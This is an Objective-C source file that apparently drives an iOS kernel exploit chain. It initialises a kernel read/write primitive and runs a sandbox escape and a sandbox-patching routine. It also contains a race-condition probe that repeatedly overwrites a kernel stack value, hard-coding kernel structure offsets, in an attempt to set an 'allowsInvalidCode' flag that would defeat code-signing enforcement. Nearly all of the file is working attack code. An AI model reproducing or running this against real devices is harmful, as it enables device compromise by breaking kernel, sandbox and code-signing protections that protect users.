#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern long ptrace(int request, pid_t pid, void* addr, int data);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (gKmapMin == 0 || gKmapMax <= gKmapMin) return NO;
    if (addr < gKmapMin || addr >= gKmapMax) return NO;
    if (size > gKmapMax - addr) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gEVA = 0;
static volatile uint64_t gECycles = 0;

static void* P1eWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    TXMP1_LOG(@"worker mmap p=%p errno=%d", p, errno);
    if (p == MAP_FAILED) { gEStage = -1; return NULL; }
    gEVA = (uint64_t)p;
    gEStage = 1;
    while (gEStage == 1) usleep(1000);
    uint64_t cyc = 0;
    while (gEStage == 10) {
        mprotect(p, 0x4000, PROT_READ | PROT_EXEC);
        mprotect(p, 0x4000, PROT_READ | PROT_WRITE);
        cyc++;
        if ((cyc & 0xff) == 0) gECycles = cyc;
    }
    gECycles = cyc;
    munmap(p, 0x4000);
    return NULL;
}

static int P1eFindCandidates(uint64_t ksBase, uint32_t* offsOut, int maxOut) {
    uint8_t* buf = (uint8_t*)malloc(0x4000);
    memset(buf, 0, 0x4000);
    int n = 0;
    if (TXMP1Read(ksBase, buf, 0x4000)) {
        for (uint32_t o = 0; o + 0x20 <= 0x4000; o += 8) {
            uint32_t s = *(uint32_t*)(buf + o);
            uint32_t f1 = *(uint32_t*)(buf + o + 4);
            uint32_t f2 = *(uint32_t*)(buf + o + 8);
            uint32_t na = *(uint32_t*)(buf + o + 0xc);
            if (s == 0x2a && f1 == 0 && f2 == 0 && na == 3) {
                if (n < maxOut) offsOut[n] = o;
                n++;
            }
        }
    }
    free(buf);
    return n < maxOut ? n : maxOut;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1e (kstack+0xf0 + race-hammer selector 0x2a->0x29, no SLIST writes)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly (no panic): %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", slide, info.kernelBase);
      gKmapMin = 0xffffffd000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          TXMP1_LOG(@"layout resolve failed");
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, d1 = 0, d2 = 0; uint32_t ctid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &d1, &d2, &ctid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      TXMP1_LOG(@"selfTask=%#llx txmAS=%#llx csflags=%#x", selfTask, txmAS, csflags0);

      // Check if txmAS is readable via KRW (TXM addr_space struct)
      uint64_t asQ[8] = {0};
      BOOL asOk = TXMP1Read(txmAS, asQ, sizeof(asQ));
      uint8_t allow0 = 0;
      BOOL allowRead0 = TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS readable=%d allowByteBefore ok=%d val=%u q0..3=%#llx %llx %llx %llx",
                asOk, allowRead0, allow0, asQ[0], asQ[1], asQ[2], asQ[3]);

      gEStage = 0; gEPort = 0; gEVA = 0; gECycles = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1eWorker, NULL);
      for (int i = 0; i < 2000 && gEStage != 1; i++) usleep(1000);

      // Start mprotect loop so stack contains fresh txm_call_t remnants
      __sync_synchronize();
      gEStage = 10;

      uint64_t wThread = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThread);
      uint64_t kstackRaw = (rok && wThread) ? TXMP1Read64(wThread + 0xf0) : 0;
      uint64_t ksBase = RCDemoPointerForAccess(kstackRaw);
      uint64_t savedStateRaw = (wThread) ? TXMP1Read64(wThread + 0x150) : 0;
      uint64_t savedState = RCDemoPointerForAccess(savedStateRaw);
      uint64_t savedSP = 0, savedPC = 0;
      TXMP1Read(savedState + 0x60, &savedSP, 8);
      TXMP1Read(savedState + 0x58, &savedPC, 8);
      TXMP1_LOG(@"worker thread=%#llx kstack(+0xf0) raw=%#llx -> %#llx (align=%#llx) savedState(+0x150)=%#llx savedSP=%#llx savedPC=%#llx",
                wThread, kstackRaw, ksBase, (uint64_t)(ksBase & 0x3fff), savedState, savedSP, savedPC);

      uint64_t pAddr = 0;
      if (ksBase >= gKmapMin && ksBase + 0x4000 <= gKmapMax) {
          uint32_t o1[32], o2[32], o3[32];
          int n1 = P1eFindCandidates(ksBase, o1, 32);
          usleep(50000);
          int n2 = P1eFindCandidates(ksBase, o2, 32);
          usleep(50000);
          int n3 = P1eFindCandidates(ksBase, o3, 32);
          TXMP1_LOG(@"txm_call candidates per scan: %d, %d, %d", n1, n2, n3);
          for (int a = 0; a < n1 && !pAddr; a++) {
              BOOL in2 = NO, in3 = NO;
              for (int b = 0; b < n2; b++) if (o1[a] == o2[b]) in2 = YES;
              for (int c = 0; c < n3; c++) if (o1[a] == o3[c]) in3 = YES;
              if (in2 && in3) {
                  uint64_t cand = ksBase + o1[a];
                  uint64_t cs0 = TXMP1Read64(cand - 0x20); // wrapper_sp[0] = vararg0 = txmAS handle
                  uint64_t cs0Masked = RCDemoPointerForAccess(cs0);
                  uint64_t arg1 = TXMP1Read64(cand - 0x18);
                  TXMP1_LOG(@"common cand p=%#llx off=%#x caller_sp[0]=%#llx (masked=%#llx txmAS=%#llx) arg1=%#llx va=%#llx",
                            cand, o1[a], cs0, cs0Masked, txmAS, arg1, gEVA);
                  if (arg1 == gEVA || cs0Masked == txmAS || (cs0 & 0xffffffffULL) == (txmAS & 0xffffffffULL)) {
                      pAddr = cand;
                  }
              }
          }
      }
      TXMP1_LOG(@"selected pAddr=%#llx (0 if not found)", pAddr);

      BOOL hit = NO;
      uint64_t writes = 0;
      if (pAddr) {
          uint64_t origP0 = TXMP1Read64(pAddr);
          uint32_t naNow = 0;
          TXMP1Read(pAddr + 0xc, &naNow, 4);
          TXMP1_LOG(@"pre-race [p]=%#llx num_args=%u", origP0, naNow);
          if ((origP0 & 0xffffffffULL) == 0x2aULL && (origP0 >> 32) == 0) {
              uint64_t modVal = (origP0 & 0xffffffff00000000ULL) | 0x29ULL;
              struct timespec tsStart, tsNow;
              clock_gettime(CLOCK_MONOTONIC, &tsStart);
              while (1) {
                  // tight burst of 200 KRW writes of selector 0x29
                  for (int i = 0; i < 200; i++) {
                      if (krw_kwrite64(pAddr, modVal) == KRWStatusOK) writes++;
                  }
                  // check allowsInvalidCode byte if readable
                  uint8_t ab = 0;
                  BOOL aok = allowRead0 ? TXMP1Read(txmAS + 0x30, &ab, 1) : NO;
                  if (aok && (ab & 1)) {
                      hit = YES;
                      TXMP1_LOG(@"RACE HIT DETECTED! allowsInvalidCode byte=%u after %llu writes", ab, (unsigned long long)writes);
                      break;
                  }
                  clock_gettime(CLOCK_MONOTONIC, &tsNow);
                  double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
                  if (elapsed >= 8.0) {
                      TXMP1_LOG(@"race window ended (8s) writes=%llu hitByte=%d", (unsigned long long)writes, (int)ab);
                      break;
                  }
              }
          }
      }

      gEStage = 99;
      __sync_synchronize();
      pthread_join(wth, NULL);

      uint8_t allowAfter = 0;
      BOOL allowReadAfter = TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      uint32_t csAfter = 0;
      TXMP1Read(procRO + 0x24, &csAfter, 4);
      TXMP1_LOG(@"POST race: mprotect cycles=%llu writes=%llu allowByte ok=%d after=%u (was %u) csflags=%#x hit=%d",
                (unsigned long long)gECycles, (unsigned long long)writes, allowReadAfter, allowAfter, allow0, csAfter, hit);

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
